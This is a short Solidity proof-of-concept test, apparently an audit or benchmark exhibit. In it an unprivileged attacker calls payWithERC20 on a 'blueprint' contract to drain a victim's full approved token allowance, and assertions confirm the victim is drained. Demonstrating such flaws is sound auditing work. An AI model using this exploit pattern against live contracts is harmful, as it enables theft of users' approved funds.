// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_260_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Admin enables the payment token and sets a realistic create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim only approves the protocol; never calls createAgentWithToken.
        mockToken.mint(victim, 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 100e18);

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // Unprivileged attacker drains the victim's full allowance.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        assertEq(mockToken.balanceOf(victim), victimBefore - 100e18, "victim not drained");
        assertEq(mockToken.balanceOf(attacker), attackerBefore + 100e18, "attacker not enriched");
    }
}
